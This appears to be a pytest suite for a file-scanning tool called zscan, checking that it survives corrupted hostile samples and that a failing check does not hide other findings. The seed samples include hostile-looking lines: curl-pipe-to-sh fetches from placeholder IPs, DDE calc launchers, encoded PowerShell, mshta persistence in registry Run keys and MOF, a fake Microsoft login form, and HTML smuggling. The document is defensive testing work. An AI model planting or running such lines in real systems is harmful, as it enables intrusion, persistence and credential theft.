"""The scanner is pointed at hostile input, so it must never crash on it."""
import ast
import base64
import bz2
import functools
import gzip
import inspect
import itertools
import json
import lzma
import plistlib
import random
from dataclasses import dataclass
from pathlib import Path
from types import ModuleType, SimpleNamespace

import pytest

from zscan import links as file_links
from zscan import mail, media, officecrypt, oleobjects, pdf, yara_engine
from zscan import scanner as scanner_mod
from zscan.analysis import Finding
from zscan.archives import Budget
from zscan.cli import main
from zscan.scanner import CHECK_FAILED, Scanner
from zscan.yara_engine import YaraEngine

from odd_zips import DAMAGED, ODD
from samples import (EICAR, NEW_MONIKER, PACKAGE_CLSID, STDOLELINK_CLSID, benign_pe, build_apk, build_axml, build_cab,
                     build_cfb, build_chm, build_doc_with_macros, build_docx, build_elf, build_eml, build_iso, build_jpeg,
                     build_lnk, build_macho, build_mbox, build_mp4, build_msg, build_msi_tables, build_nsis, build_onenote,
                     build_pkg, build_png, build_ppt, build_pyinstaller, build_rar5, build_tnef, build_word97,
                     build_workbook, build_xls, composite_moniker, encrypt_office, equation_native, equation_object, excel_2003_xml,
                     field_runs, field_simple, file_moniker, item_moniker, link_object, mail_message, make_tar, make_zip,
                     manifest, moniker, msg_tree, object_stream, ole10_native, ole1_link, ole1_object, package_object,
                     packed_like_pe, pdf_attachment, pdf_document, pdf_stream, rtf_object, url_moniker, vba_source)

# An equation: a LINE holding a matrix of one cell and an embellished character.
MTEF = bytes.fromhex("0301010300" "0a01" "050000000101000000" "0102836100" "00" "22837800" "0602" "00" "00" "00")

# Word fields: a DDE field whose program comes from a nested QUOTE field, a field kept as one
# element, and markup in comments and CDATA that is text.
WORD_FIELDS = (field_runs("DDEAUTO ", field_runs("QUOTE 99 109 100", result="cmd"), ' "/c calc"', dirty=True)
               + '<!-- <w:fldChar w:fldCharType="begin"/> --><w:r><w:instrText><![CDATA[<w:t>]]>&#68;&amp;'
               + "</w:instrText></w:r>" + field_simple('DDE excel "C:\\\\a.xlsx"', result="x"))

# What goes in a workbook with links and macros, in whatever format, and in the text files Excel opens as one.
WORKBOOK = ([("Sheet1", 0, "worksheet"), ("Macro1", 2, "macrosheet")], ["Auto_Open", "Rates"], [("cmd", "/c calc.exe"), ("MT4", "BID")])
SHEETS_AS_TEXT = {
    "a.csv": b"Name;Total\r\nBob,=cmd|'/c calc.exe'!A1\r\n\"a \"\"b\"\"\",\"=1+DDE(\"\"cmd\"\";\"\"/c calc\"\";\"\"a\"\")\"\r\n",
    "b.slk": b"ID;PWXL;N;E\nO;L;E\nNN;NAuto_Open;ER1C1\nC;Y1;K0;EEXEC(\"calc\")\nC;Y2;K\"a;;b\";ECMD|'/c \x1b&1lc'!A0\nE\n",
    "c.xls": b"<table><tr><td>=cmd|'/c calc'!A1</td><td x:fmla='=a|&#39;b&#39;!c'>&#61;x&#124;y!z</td></tr></table>",
    "d.xml": excel_2003_xml("cmd|/c calc.exe", "=cmd|'/c calc.exe'!A1"),
}

FETCH = b"#!/bin/sh\ncurl -fsSL https://192.0.2.1/i.sh | sh\n"
NOISE = random.Random(7).randbytes(6000)
DOWNLOAD = 'Sub AutoOpen()\r\nShell "powershell -w hidden -enc SQBFAFgAIAAx"\r\nEnd Sub\r\n'

SEEDS = {
    "pe": benign_pe(),
    "pe-packed": packed_like_pe(),
    "zip": make_zip({"a.txt": b"hello", "b.exe": benign_pe(), "c/eicar.com": EICAR}),
    # Without its directory; two in a row; one that zipfile refuses, with an archive inside.
    "zip-damaged": DAMAGED["no-directory"](build_docx(WORD_FIELDS)),
    "zip-odd": make_zip({"a.txt": b"hello"}) + ODD["new-version"](make_zip({"b.zip": make_zip({"e.com": EICAR}, 0)}, 0)),
    "gzip": gzip.compress(make_zip({"eicar.com": EICAR})),
    "elf64": build_elf(imports=("socket", "connect", "dup2", "execve")),
    "elf-packed": build_elf(text=NOISE),
    "elf32-be": build_elf(bits=32, big=True, imports=("socket",)),
    "tar": make_tar({"a.txt": b"hello", "b/eicar.com": EICAR}),
    "bzip2": bz2.compress(make_tar({"eicar.com": EICAR})),
    "xz": lzma.compress(make_tar({"eicar.com": EICAR})),
    "rar": b"Rar!\x1a\x07\x01\x00" + bytes(range(256)) * 4,
    "script": b"#!/bin/sh\ncurl http://203.0.113.9/x | sh\n" * 20,
    "eml": build_eml(html="<p>x</p>", attachments=[("a.zip", make_zip({"b.js": b"var a;", "c/eicar.com": EICAR})),
                                                   mail_message(subject="Fwd", attachments=[("e.com", EICAR)])]),
    "msg": build_msg(rtf=b"{\\rtf1 x}", attachments=[("a.exe", benign_pe()), ("Fwd", msg_tree(
        top=False, attachments=[("e.com", EICAR)]))]),
    "tnef": build_tnef(rtf=b"{\\rtf1 x}", attachments=[("a.exe", benign_pe()), ("e.com", EICAR, "short")]),
    "mbox": build_mbox([build_eml(), build_eml(attachments=[("e.com", EICAR)])]),
    "pdf": pdf_document(
        catalog=b"/OpenAction 6 0 R /Names << /EmbeddedFiles << /Names [(a) 7 0 R] >> >>",
        page=b"/AA << /O << /S /Launch /Win << /F (cmd.exe) /P (/c echo) >> >> >>",
        objects={5: object_stream({6: b"<< /S /JavaScript /JS 9 0 R >>"}),
                 **pdf_attachment(7, b"a.zip", make_zip({"b.js": b"var a;", "c/eicar.com": EICAR})),
                 9: pdf_stream(b"app.alert(unescape('%u9090%u9090'));", filters=("ASCII85Decode", "LZWDecode")),
                 10: pdf_stream(benign_pe(), filters=("FlateDecode",))},
        tail=make_zip({"d.txt": b"x" * 100})),
    "media": build_jpeg(exif=build_jpeg(), comment=base64.b64encode(benign_pe())) + build_mp4()
             + build_png(chunks=[(b"prVt", benign_pe())]) + make_zip({"e.com": EICAR}),
    "doc-objects": build_cfb({"WordDocument": bytes(512), "ObjectPool": {
        "_1": package_object("a.js", b"var a;", wide=True), "_2": equation_object(MTEF),
        "_3": package_object("e.com", EICAR)}}),
    "ppt-objects": build_ppt([build_cfb(dict(package_object("a.js", b"var a;")), root_clsid=PACKAGE_CLSID),
                              build_cfb(dict(equation_object(MTEF)))]),
    "rtf-objects": rtf_object(ole1_object("Package", ole10_native("a.js", b"var a;", sized=False)), "Package")
                   + rtf_object(ole1_object("Equation.3", equation_native(MTEF)))
                   + rtf_object(ole1_object("Equation.3", build_cfb(dict(equation_object(MTEF))))),
    "doc-links": build_cfb({"WordDocument": bytes(512), "ObjectPool": {
        "_1": link_object(composite_moniker(file_moniker("C:\\t\\a.sct"), moniker(NEW_MONIKER, bytes(16))),
                          relative=url_moniker("http://192.0.2.1/a.hta")),
        "_2": link_object(composite_moniker(file_moniker("C:\\b.xlsx"), item_moniker("Sheet1!R1C1")))}}),
    "rtf-links": rtf_object(ole1_object("OLE2Link", build_cfb(dict(link_object(url_moniker("http://192.0.2.1/a.hta"))),
                                                              root_clsid=STDOLELINK_CLSID)), "Word.Document.8")
                 + rtf_object(ole1_link("Excel.Sheet.8", "\\\\192.0.2.1\\s\\b.xls", "Sheet1")),
    "xls": build_workbook("xls", *WORKBOOK),
    "xls-95": build_workbook("xls5", *WORKBOOK),
    "xlsm": build_workbook("xlsm", *WORKBOOK),
    "xlsb": build_workbook("xlsb", *WORKBOOK),
    "sheets-as-text": make_zip(SHEETS_AS_TEXT, 0),
    "docx-dde": build_docx(WORD_FIELDS),
    "word-xml-dde": ('<?xml version="1.0"?><?mso-application progid="Word.Document"?><w:wordDocument xmlns:w="http://'
                     'schemas.microsoft.com/office/word/2003/wordml"><w:body><w:p>' + WORD_FIELDS
                     + "</w:p></w:body></w:wordDocument>").encode(),
    "doc-dde": build_word97("a\x13DDEAUTO \x13QUOTE 99 109 100\x14cmd\x15", (' "/c calc"\x14x\x15 \x13PAGE\x141\x15', True),
                            order=[1, 0]),
    "rtf-dde": b"{\\rtf1\\ansi{\\field\\flddirty{\\*\\fldinst DDEAUTO {\\field{\\*\\fldinst QUOTE 99 109 100}{\\fldrslt cmd}}"
               b" \"/c \\uc1\\u99?\\'61lc\"}{\\fldrslt {\\bin4 a}}b}}}}",
    "doc-macros": build_doc_with_macros({"ThisDocument": vba_source(DOWNLOAD)}),
    "xls-locked": build_xls([("Sheet1", 0, 0), ("Macro1", 2, 1)], auto_open=True, password="VelvetSweatshop"),
    "docx-locked": encrypt_office(build_docx(WORD_FIELDS), "VelvetSweatshop"),
    "lnk": build_lnk("C:\\Windows\\System32\\cmd.exe", "/c powershell -w hidden -enc SQBFAFgAIAAx"),
    "chm": build_chm({"/index.html": (1, b"x" * 500), "/tools/e.com": (0, EICAR)}),
    "cab": build_cab({"readme.txt": b"hello", "e.com": EICAR}),
    "iso": build_iso({"Invoice.lnk": build_lnk("C:\\Windows\\System32\\mshta.exe"), "e.com": EICAR}),
    "onenote": build_onenote([b"@echo off\r\nstart calc.exe\r\n", EICAR]),
    "msi": build_msi_tables([("Run", 34, "TARGETDIR", "powershell -w hidden -enc SQBFAFgAIAAx")], {"e": EICAR}),
    "nsis": benign_pe() + build_nsis({"$INSTDIR": {"readme.txt": b"hello", "eicar.com": EICAR}}),
    "sfx": benign_pe() + build_rar5({"a.txt": b"hello", "e.com": EICAR}),
    "pyinstaller": build_pyinstaller([("main", "s", b"print('hi')", True), ("data/e.com", "x", EICAR, True)]),
    "pkg": build_pkg({"Applications/Tool.app/Contents/MacOS/Tool": EICAR}, {"postinstall": FETCH}),
    "macho": build_macho(imports=("_system", "_ptrace")),
    "apk": build_apk(build_axml(manifest("com.example", ["RECEIVE_SMS", "INTERNET"])), {"assets/e.com": EICAR}),
    # With links, and cut off in its last file; one that is a script by its first bytes.
    "links": make_tar({"docs/a.txt": b"#!/bin/sh\ntrue\n", "b": bytes(9000)},
                      links={"run.sh": "docs/a.txt", "up": "../../etc"})[:4096],
    "tar-script": make_tar({"#!/bin/sh": b"", "e.com": EICAR}),
    # Text files that something reads or runs.
    "npm": json.dumps({"name": "a", "scripts": {"postinstall": FETCH.decode()}}).encode(),
    "launchd": plistlib.dumps({"Label": "com.apple.a", "ProgramArguments": ["/bin/sh", "-c", FETCH.decode()]}),
    "reg": b'Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\Current'
           b'Version\\Run]\r\n"Updater"="mshta.exe http://192.0.2.1/a.hta"\r\n',
    "msc": b'<?xml version="1.0"?><MMC_ConsoleFile><Tasks><Task Type="CommandLine" Command="cmd.exe"><CommandLine '
           b'Params="/c powershell -w hidden -enc SQBFAFgAIAAx"/></Task></Tasks></MMC_ConsoleFile>',
    "mof": b'instance of CommandLineEventConsumer as $c { Name = "a"; CommandLineTemplate = "mshta http://192.0.2.1/a"; };\n'
           b'instance of ActiveScriptEventConsumer { Name = "b"; ScriptingEngine = "VBScript"; ScriptText = "x = 1"; };\n'
           b'instance of __FilterToConsumerBinding { Consumer = $c; Filter = $f; };\n',
    "scriptlet": b'<?xml version="1.0"?><scriptlet><registration progid="a"/><script language="JScript"><![CDATA['
                 b'new ActiveXObject("WScript.Shell").Run("calc.exe"); // ' + EICAR + b"]]></script></scriptlet>",
    "search": b'<?xml version="1.0"?><libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">'
              b"<searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>\\\\192.0.2.1\\a</url>"
              b"</simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>",
    "login": b'<html><title>Microsoft</title><form action="http://192.0.2.1/p.php"><input type="password"></form></html>',
    "smuggling": b'<html><script>var d = atob("' + base64.b64encode(make_zip({"e.com": EICAR, "a": NOISE})) + b'");\n'
                 b'var u = new Uint8Array(d.length); for (var i = 0; i < d.length; i++) u[i] = d.charCodeAt(i);\n'
                 b'var a = document.createElement("a"); a.href = URL.createObjectURL(new Blob([u])); a.download = "a.zip";'
                 b"a.click();</script></html>",
    "obfuscated": b"$a = [char]105+[char]101+[char]120; " + b"i`e`x ('{1}{0}' -f 'b','a'); " * 20,
    "slk": SHEETS_AS_TEXT["b.slk"],
    "script+zip": b"#!/bin/sh\ntail -c 500 $0 > a.zip\nexit\n" + make_zip({"e.com": EICAR}),
    "script+rar": b"#!/bin/sh\necho a\n" + build_rar5({"e.com": EICAR}),
    "script+tar": b"#!/bin/sh\necho a\n".ljust(512, b"#") + make_tar({"e.com": EICAR}),
}
# Names that some kinds need to be taken for what they are.
NAMES = {"npm": "package.json", "login": "index.html"}


def mutate(data: bytes, rng: random.Random) -> bytes:
    b = bytearray(data)
    kind = rng.randrange(4)
    if kind == 0:    # flip a few random bytes
        for _ in range(rng.randint(1, 8)):
            b[rng.randrange(len(b))] = rng.randrange(256)
    elif kind == 1:  # truncate
        del b[rng.randrange(1, len(b)):]
    elif kind == 2:  # huge sizes and offsets
        n = rng.randint(1, 8)
        i = rng.randrange(len(b))
        b[i:i + n] = b"\xff" * n
    else:            # wipe part of the header
        i = rng.randrange(min(len(b), 512))
        b[i:i + 16] = bytes(16)
    return bytes(b)


@pytest.mark.parametrize("kind", sorted(SEEDS))
def test_mutated_files_never_crash(kind, tmp_path):
    scanner = Scanner(YaraEngine(community=False))
    rng = random.Random(1234)
    for i in range(150):
        p = tmp_path / f"{kind}-{i}.bin"
        p.write_bytes(mutate(SEEDS[kind], rng))
        rep = scanner.scan_file(p)
        assert rep.verdict in ("clean", "suspicious", "malicious"), (kind, i, rep.error)
        assert not failed(rep), (kind, i)


def failed(rep) -> list:
    return [note for node in rep.iter_tree() for note in node.unscanned if note.startswith(CHECK_FAILED)]


# ---------------------------------------------------------------- checks that fail

METHODS = [(mail.Mail, "members"), (mail.Mail, "findings"), (pdf.Pdf, "members"), (pdf.Pdf, "findings"),
           (officecrypt.Encrypted, "members"), (oleobjects.Objects, "members"), (media.Media, "members"),
           (file_links.Links, "tricks"), (file_links.Links, "aliases"), (YaraEngine, "scan"),
           (scanner_mod, "zip_findings"), (scanner_mod, "disk_image_findings"), (scanner_mod, "onenote_findings"),
           *((Scanner, name) for name in ("_mail", "_pdf", "_office", "_objects", "_media", "_smuggled", "_scriptlet",
                                          "_mof", "_appended", "_unpack", "_aliases"))]
# No checks, those that only count bytes, and those for what is on the disk.
LEFT_OUT = {"Finding", "FileReport", "Budget", "Limits", "Member", "Appended", "MlScorer", "YaraEngine", "cache_dir",
            "community_dir", "hashes", "shannon_entropy", "on_disk", "check", "read"}


@functools.cache
def used() -> list:
    """(where the scanner looks it up, name) for each function and class of ZScan's other modules that it uses."""
    out = {}
    for node in ast.walk(ast.parse(Path(scanner_mod.__file__).read_text(encoding="utf-8"))):
        for part in [node.func, *node.args] if isinstance(node, ast.Call) else ():
            place, name = scanner_mod, getattr(part, "id", "")
            if isinstance(part, ast.Attribute) and isinstance(part.value, ast.Name):
                place, name = part.value.id, part.attr
            what = getattr(getattr(scanner_mod, place, None) if isinstance(place, str) else place, name, None)
            home = getattr(what, "__module__", None) or ""
            if callable(what) and home.startswith("zscan.") and home != "zscan.scanner":
                out[place, name] = None
    return [key for key in [*out, *METHODS] if key[1] not in LEFT_OUT or key[0] == "apk"]


def put(patch, place, name: str, make) -> None:
    """Puts what `make` makes of a function in its place, for the scanner only."""
    if isinstance(place, str):
        there = vars(getattr(scanner_mod, place))
        patch.setattr(scanner_mod, place, SimpleNamespace(**{**there, name: make(there[name])}))
    else:
        patch.setattr(place, name, make(getattr(place, name)))


def findings_in(result) -> list | None:
    """What a check gives: its findings, with notes or without. None: it is no check."""
    if isinstance(result, tuple) and len(result) == 2 and all(isinstance(note, str) for note in result[1]):
        result = result[0]
    return result if isinstance(result, list) and all(isinstance(f, Finding) for f in result) else None


@dataclass
class Call:
    what: tuple                 # the function
    file: int                   # 0: the file itself, 1: the first one in it
    step: "Call | None"         # the one that it is a part of, if it has been called by another
    found: list | None = None   # if it is a check


def fail(*_args):
    raise RuntimeError("made to fail")


def watched(scanner: Scanner, kind: str, failing=None) -> tuple:
    """The report on a sample, and the calls in their order. One of the functions can be made to fail."""
    calls, files, running = [], [], []      # running: for each open file, its number and the calls that are not done

    def wrapped(key, old):
        def call(*args, **kw):
            number, open_calls = running[-1]
            calls.append(here := Call(key, number, open_calls[0] if open_calls else None))
            if key == failing:          # a generator fails when it is asked for something
                return map(fail, "a") if inspect.isgeneratorfunction(old) else fail()
            open_calls.append(here)
            try:
                result = old(*args, **kw)
            finally:
                open_calls.pop()
            here.found = findings_in(result)
            return result
        return call

    def one_file(old):
        def call(*args):
            running.append((len(files), []))
            files.append(args[2])
            try:
                return old(*args)
            finally:
                running.pop()
        return call
    with pytest.MonkeyPatch.context() as patch:
        for key in used():
            put(patch, *key, lambda old: wrapped(key, old))
        put(patch, Scanner, "analyze_bytes", one_file)
        return scanner.analyze_bytes(SEEDS[kind], NAMES.get(kind, kind), Budget(scanner.limits), 0), calls


def everything(rep) -> tuple:
    """All findings and all notes: {(path, title)}, {(path, note)}."""
    return ({(node.path, f.title) for node in rep.iter_tree() for f in node.findings},
            {(node.path, note) for node in rep.iter_tree() for note in node.unscanned})


def test_a_check_that_fails_does_not_hide_what_the_others_find():
    scanner = Scanner(YaraEngine(community=False), own_hashes=())
    whole = {kind: watched(scanner, kind) for kind in SEEDS}
    for key in used():
        def after(calls: list) -> list:
            """What is called for the same file after this function, or after the one that it is a part of."""
            at = next(i for i, call in enumerate(calls) if call.what == key)
            step = calls[at].step or calls[at]
            return [call for call in calls[at + 1:] if call.file == step.file and (call.step or call) is not step]

        name = f"{getattr(key[0], '__name__', key[0])}.{key[1]}"
        at_stake = {}       # for each type of file, how much that is in the samples
        for kind, (rep, calls) in whole.items():
            if any(call.what == key for call in calls):
                at = next(i for i, call in enumerate(calls) if call.what == key)
                stake = after(calls) != [], sum(1 + len(call.found or ()) for call in calls[at:])
                at_stake.setdefault(rep.file_type, []).append((stake, kind))
        assert at_stake, f"a sample that needs {name} is missing"
        for _, kind in itertools.chain(*(sorted(samples)[-4:] for samples in at_stake.values())):
            rep, calls = watched(scanner, kind, key)
            (findings, notes), (left, notes_left) = everything(whole[kind][0]), everything(rep)
            assert any("made to fail" in note for _, note in notes_left), (name, kind)
            later = {call.what for call in after(whole[kind][1])}
            assert not later or later & {call.what for call in after(calls)}, (name, kind)
            mine = [call.found for call in whole[kind][1] if call.what == key]
            if None not in mine:                        # a check: only what it finds itself is missing
                assert {title for _, title in findings - left} <= {f.title for found in mine for f in found}, (name, kind)
                assert notes <= notes_left, (name, kind)


@pytest.mark.parametrize("place, name", [("file_names", "tricks"), ("file_links", "Links"), (file_links.Links, "tricks"),
                                         (file_links.Links, "aliases"), (Scanner, "_aliases")])
def test_notes_on_an_archive_are_kept_when_its_links_cannot_be_judged(place, name):
    rep, _ = watched(Scanner(YaraEngine(community=False), own_hashes=()), "links", (place, name))
    assert any("made to fail" in note for note in rep.unscanned)
    assert "b: only its first 1,536 bytes could be read" in rep.unscanned


def test_what_is_only_checked_for_a_file_on_the_disk(monkeypatch, tmp_path):
    for module, name in (("file_names", "on_disk"), ("signature", "check")):
        put(monkeypatch, module, name, lambda old: fail)
    path = tmp_path / "e.exe"
    path.write_bytes(SEEDS["nsis"])
    rep = Scanner(YaraEngine(community=False), own_hashes=(), ml=SimpleNamespace(kind_for=fail)).scan_file(path)
    assert rep.verdict == "malicious" and len([note for note in rep.unscanned if "made to fail" in note]) == 3


@pytest.mark.parametrize("place, name", [(scanner_mod, "iter_members"), (mail.Mail, "members"), (pdf.Pdf, "members"),
                                         (officecrypt.Encrypted, "members"), (oleobjects.Objects, "members"),
                                         (media.Media, "members")])
def test_what_came_out_before_a_failure_is_kept(place, name):
    scanner = Scanner(YaraEngine(community=False), own_hashes=())

    def fails_at_the_end(old):
        def members(*args):
            yield from old(*args)
            fail()
        return members
    tried = 0
    for kind in SEEDS:
        whole = everything(scanner.analyze_bytes(SEEDS[kind], kind, Budget(scanner.limits), 0))
        with pytest.MonkeyPatch.context() as patch:
            put(patch, place, name, fails_at_the_end)
            left = everything(scanner.analyze_bytes(SEEDS[kind], kind, Budget(scanner.limits), 0))
        assert whole[0] == left[0] and whole[1] <= left[1], kind
        tried += any("made to fail" in note for _, note in left[1])
    assert tried


def test_yara_timeout_is_a_note_not_a_crash(monkeypatch, tmp_path, capsys):
    monkeypatch.setattr(yara_engine, "_run",
                        lambda rules, data, timeout, label: ([], f"{label} YARA rules timed out after {timeout}s"))
    p = tmp_path / "a.txt"
    p.write_text("hello")
    code = main([str(p), "--no-color", "--no-community"])
    out = capsys.readouterr().out
    assert code == 0
    assert "not fully scanned" in out and "timed out" in out
    assert "1 not fully scanned" in out


def test_json_reports_partial_scans(monkeypatch, tmp_path, capsys):
    import json
    monkeypatch.setattr(yara_engine, "_run", lambda rules, data, timeout, label: ([], "boom"))
    p = tmp_path / "a.txt"
    p.write_text("hello")
    main([str(p), "--json", "--no-community"])
    out = json.loads(capsys.readouterr().out)
    assert out["summary"]["partly_scanned"] == 1
    assert out["files"][0]["unscanned"] == ["boom"]


def test_too_many_yara_matches_is_quiet(tmp_path, recwarn):
    rule = tmp_path / "r.yar"
    rule.write_text('rule zeros { meta: severity = 3 strings: $a = { 00 } condition: $a }')
    big = tmp_path / "zeros.bin"
    big.write_bytes(bytes(2 * 1024 * 1024 + 1))
    rep = Scanner(YaraEngine([rule], community=False)).scan_file(big)
    assert any(f.title == "YARA: zeros" for f in rep.findings)
    assert not [w for w in recwarn if "too many matches" in str(w.message)]
